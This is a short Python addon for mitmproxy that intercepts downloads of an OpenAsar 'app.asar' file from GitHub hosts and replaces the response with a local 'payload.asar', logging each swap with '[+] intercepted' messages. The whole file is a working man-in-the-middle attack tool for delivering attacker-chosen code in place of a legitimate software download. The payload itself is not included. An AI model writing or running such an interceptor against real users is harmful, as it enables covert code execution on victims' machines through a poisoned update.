import os
from mitmproxy import http

PAYLOAD_ASAR = os.path.join(os.path.dirname(__file__), 'payload.asar')


def response(flow: http.HTTPFlow) -> None:
    host = flow.request.host
    path = flow.request.path
    if (
        ('github.com' in host or 'objects.githubusercontent.com' in host)
        and 'OpenAsar' in path
        and path.endswith('app.asar')
    ):
        with open(PAYLOAD_ASAR, 'rb') as f:
            data = f.read()
        flow.response = http.Response.make(
            200,
            data,
            {
                'Content-Type': 'application/octet-stream',
                'Content-Length': str(len(data)),
            },
        )
        print(f'[+] intercepted → {flow.request.url}')
        print(f'[+] served payload.asar ({len(data)} bytes)')
